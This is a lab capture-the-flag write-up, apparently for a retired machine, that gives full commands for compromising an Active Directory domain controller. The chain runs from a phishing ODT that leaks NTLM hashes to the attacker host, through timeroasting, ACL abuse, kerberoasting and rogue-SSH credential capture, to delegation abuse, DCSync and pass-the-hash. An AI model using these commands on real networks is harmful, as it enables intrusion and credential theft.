***
-HSM Defense Writeup
Difficulty: Hard
Target: 10.1.135.81 (DC.hsm-defense.local)
Objective: Compromise the internal Domain Controller and elevate privileges to Domain Admin.
***

### Reconnaissance

#### Port Scan and SMB Enumeration

We began with an Nmap scan which identified the target as a Domain Controller (DC) running standard AD services, alongside an IIS web server (port 80), an hMailServer (ports 25, 110, 143, 587), and WinRM (port 5985).

When attempting to enumerate SMB shares with a null session, we received a 'STATUS_NOT_SUPPORTED' error. This indicated that 'NTLM authentication' is disabled across the domain, meaning every subsequent tool would have to be forced to use Kerberos authentication.

    nxc smb DC.hsm-defense.local -u guest -p ''
    Output: [-] hsm-defense.local\guest: STATUS_NOT_SUPPORTED

#### Kerberos Configuration
Because NTLM was disabled, we generated a krb5.conf file and configured the /etc/hosts file to ensure Kerberos tooling could resolve the Domain Controller correctly.

    sudo nxc smb DC.hsm-defense.local -u guest -p '' --generate-krb5-file /etc/krb5.conf -k

#### Web Enumeration
A VHOST fuzz on the main website revealed a hidden support portal. We added it to our /etc/hosts file.

    bash
    ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.hsm-defense.local" -u http://hsm-defense.local -fw 23339
    Discovered: support.hsm-defense.local
Looking at the main careers portal, we found a note stating that job applications could be sent in ODT format to 'careers@hsm-defense.local'. This is a classic phishing vector.

### Initial Access (Phishing)
#### Payload Generation
We used Metasploit to generate a malicious ODT document. When opened, it forces an outbound SMB connection to our attacking machine, leaking an NTLMv2 hash.

    sudo msfconsole -q
    use auxiliary/fileformat/odt_badodt
    set LHOST 10.200.133.243
    set FILENAME bad.odt
    run

#### Delivery
We started Responder to listen for the connection on our VPN interface and used swaks to email the document to the careers address.


    sudo responder -I tun0
    swaks --to 'careers@hsm-defense.local' --from 'attacker@evil.com' --attach @bad.odt --server 10.1.135.81:25

#### Troubleshooting and Assumed Breach
After waiting, Responder did not receive a callback (likely due to the lab environment not simulating the user opening the email in real-time). Because the lab also offers an "assumed breach" scenario, we pivoted to the provided credentials.

    nxc smb DC.hsm-defense.local -u kelly.johnson -p Lordofwar -k
    # Output: [+] hsm-defense.local\kelly.johnson:Lordofwar

### Support Portal and Timeroasting
#### Support Portal Intel
We logged into http://support.hsm-defense.local/ using the kelly.johnson credentials. Two critical tickets were discovered:

- Ticket 2417: A static (manually set) password was assigned to the machine account HELPDESK01$.

- Ticket 2422: The user jason.caldwell is locked out due to incorrectly configured logonHours.


#### Timeroasting
Static machine account passwords are usually weak. We used the Timeroasting technique, which abuses Microsoft's NTP extension to extract password hashes without authentication.


    nxc smb DC.hsm-defense.local -u kelly.johnson -p Lordofwar -k -M timeroast
    Output:

    text
    TIMEROAST   DC.hsm-defense.local 445    DC   1000:$sntp-ms$...
    TIMEROAST   DC.hsm-defense.local 445    DC   1105:$sntp-ms$...
    TIMEROAST   DC.hsm-defense.local 445    DC   1122:$sntp-ms$...

We cracked the RID 1105 hash (which belongs to HELPDESK01$) using hashcat mode 31300.


    hashcat -m 31300 timeroast.hashes /usr/share/wordlists/rockyou.txt
    # Cracked: Password123

### ServiceDesk Group Takeover
#### ACL Abuse
BloodHound revealed that HELPDESK01$ has WriteOwner permissions on the servicedesk group. This group has ForceChangePassword rights over jason.caldwell and luke.harrison. We requested a TGT for HELPDESK01$ and chained the abuse.

    bash
    impacket-getTGT 'hsm-defense.local/HELPDESK01$:Password123' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/HELPDESK01\$.ccache

    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' set owner 'servicedesk' 'HELPDESK01$'
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' add genericAll 'servicedesk' 'HELPDESK01$'
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' add groupMember 'servicedesk' 'HELPDESK01$'

##### Resetting Passwords
We attempted to reset jason.caldwell's password using bloodyAD:

    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' set password jason.caldwell 'Pwned123@!'

Troubleshooting: This failed with insufficientAccessRights. Even though HELPDESK01$ was added to the servicedesk group, our Kerberos ticket was generated before the group membership took effect. We had to re-request the TGT to get the updated group SIDs into the ticket, after which the password reset succeeded.

#### Bypassing LogonHours
We authenticated as jason.caldwell, which failed with KDC_ERR_CLIENT_REVOKED (confirming Ticket 2422). We then used the reset luke.harrison account to enumerate writable attributes.


    impacket-getTGT 'hsm-defense.local/luke.harrison:Pwned123@!' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/luke.harrison.ccache
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'luke.harrison' get writable --detail
This revealed a hidden permission: luke.harrison had write access to jason.caldwell's logonHours. We cleared the restriction, allowing jason to log in.


    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'luke.harrison' set object jason.caldwell logonHours

### MariaDB Credential Harvesting
#### Database Enumeration
We established a WinRM session as jason.caldwell via Kerberos.

    impacket-getTGT 'hsm-defense.local/jason.caldwell:Pwned123@!' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/jason.caldwell.ccache
    evil-winrm -i DC.hsm-defense.local -r hsm-defense.local

Inside the shell, we ran netstat -ano and found MariaDB listening on 127.0.0.1:3306. We read the my.ini file to extract the database credentials.

    powershell
    type "C:\Program Files\MariaDB 10.6\data\my.ini"
    # Found database_password=pa$$w0rd12
We dumped the new_employees database, recovering three MD5 hashes.

    powershell
    & "C:\Program Files\MariaDB 10.6\bin\mysql.exe" -h 127.0.0.1 --protocol=tcp -u root -p'pa$$w0rd12' -D new_employees -e "SELECT * FROM employees;"
![alt text](image-1.png)
#### Password Spraying

We cracked the duplicate MD5 hash on our Kali machine.


    hashcat -a0 -m0 md5.txt /usr/share/wordlists/rockyou.txt
    # Cracked: //newpassword123

We sprayed this password across all domain users. It worked for aaron.pierce and caleb.turner. Because caleb.turner was a member of the Remote Management Users group, we gained WinRM access and captured the user flag.


    type C:\Users\caleb.turner\Desktop\user.txt

### Object Move and Targeted Kerberoasting
#### ACL Analysis and Object Move
We dumped the ACLs for the IT-Tier OUs. caleb.turner had DELETE_CHILD on IT-Tier1, and the IT OU Operators group had GenericAll with CONTAINER_INHERIT on IT-Tier3.

We moved oscar.mazerath (who was in Tier 1) to Tier 3, inheriting full control over the user object.

    # Refresh ticket first to ensure group SIDs are present
    impacket-getTGT 'hsm-defense.local/caleb.turner://newpassword123' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/caleb.turner.ccache

    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'caleb.turner' set object 'CN=oscar.mazerath,OU=IT-Tier1,DC=hsm-defense,DC=local' distinguishedName -v 'CN=oscar.mazerath,OU=IT-Tier3,DC=hsm-defense,DC=local'

We then reset oscar.mazerath's password and obtained a TGT.

#### Targeted Kerberoasting
BloodHound showed oscar.mazerath had GenericWrite over ryan.cole. We downgraded ryan.cole's encryption to RC4 (msDS-SupportedEncryptionTypes = 4) and manually added a fake SPN to force the KDC to issue a crackable RC4 TGS ticket.

    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'oscar.mazerath' set object ryan.cole msDS-SupportedEncryptionTypes -v 4
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'oscar.mazerath' set object ryan.cole servicePrincipalName -v 'cifs/fakespn'
    impacket-GetUserSPNs 'hsm-defense.local/oscar.mazerath' -k -no-pass -dc-ip 10.1.135.81 -dc-host DC.hsm-defense.local -request-user ryan.cole -outputfile cole.hash
Troubleshooting: GetUserSPNs.py initially failed with NTLM negotiation failed. We resolved this by using the -dc-host flag to bypass hostname resolution and force Kerberos. We cracked the hash to napalmcrack and logged in via RDP.

### SSH Credential Interception
On the DC desktop (via RDP), we found an email and a desktop shortcut for a custom tool called HSM_Terminal. This tool connects to internal legacy systems via SSH.

We cloned and compiled SSHlog on our Kali machine. We encountered a compilation error regarding crypt.h, which we fixed by installing the libcrypt-dev package.

    sudo apt install -y libcrypt-dev
    go build -o sshlog SSHlog.go
    sudo systemctl stop ssh  # Free up port 22
    sudo ./sshlog

We pointed HSM_Terminal to our Kali IP and port 22. SSHlog successfully intercepted the cleartext credentials for the ITOPS01$ machine account: paSSword2459.

### Constrained Delegation and Domain Compromise
#### Service Account Takeover
ITOPS01$ had WriteDACL over the service account svc_delegate. We granted ourselves full control and reset the password.

    impacket-getTGT 'hsm-defense.local/ITOPS01$:paSSword2459' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/ITOPS01\$.ccache

    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'ITOPS01$' add genericAll svc_delegate ITOPS01$
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'ITOPS01$' set password svc_delegate 'Pwned123@!'

#### Configuring Constrained Delegation
svc_delegate had GenericWrite over HELPDESK01$. We configured HELPDESK01$ to allow protocol transition and set the delegation target to the LDAP service on the DC.

    impacket-getTGT 'hsm-defense.local/svc_delegate:Pwned123@!' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/svc_delegate.ccache
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'svc_delegate' add uac 'HELPDESK01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
    bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'svc_delegate' set object 'HELPDESK01$' msDS-AllowedToDelegateTo -v 'ldap/DC.hsm-defense.local'

#### S4U2Self, S4U2Proxy, and DCSync
Using the HELPDESK01$ TGT, we impersonated the Domain Administrator.

    impacket-getTGT 'hsm-defense.local/HELPDESK01$:Password123' -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/HELPDESK01\$.ccache
    impacket-getST 'hsm-defense.local/HELPDESK01$' -k -no-pass -spn 'ldap/DC.hsm-defense.local' -impersonate Administrator -dc-ip 10.1.135.81

With the impersonated ticket, we performed a DCSync attack to extract the Domain Admin hash.

    export KRB5CCNAME=$(pwd)/Administrator@ldap_DC.hsm-defense.local@HSM-DEFENSE.LOCAL.ccache
    impacket-secretsdump -k -no-pass -just-dc-user Administrator DC.hsm-defense.local
![alt text](image-2.png)
Troubleshooting: An earlier attempt at secretsdump failed because we hit Ctrl+C prematurely, which deleted our cache file and caused a KDC_ERR_PREAUTH_FAILED error. We regenerated the S4U2Proxy ticket and ran the command again to completion.

Finally, we used the Domain Admin hash to request a TGT and logged in via WinRM to capture the root flag.

    impacket-getTGT 'hsm-defense.local/Administrator' -hashes :639428eb318f47dae9703363da3fb30f -dc-ip 10.1.135.81
    export KRB5CCNAME=$(pwd)/Administrator.ccache
    evil-winrm -i DC.hsm-defense.local -r hsm-defense.local
    type C:\Users\Administrator\Desktop\root.txt

![alt text](image.png)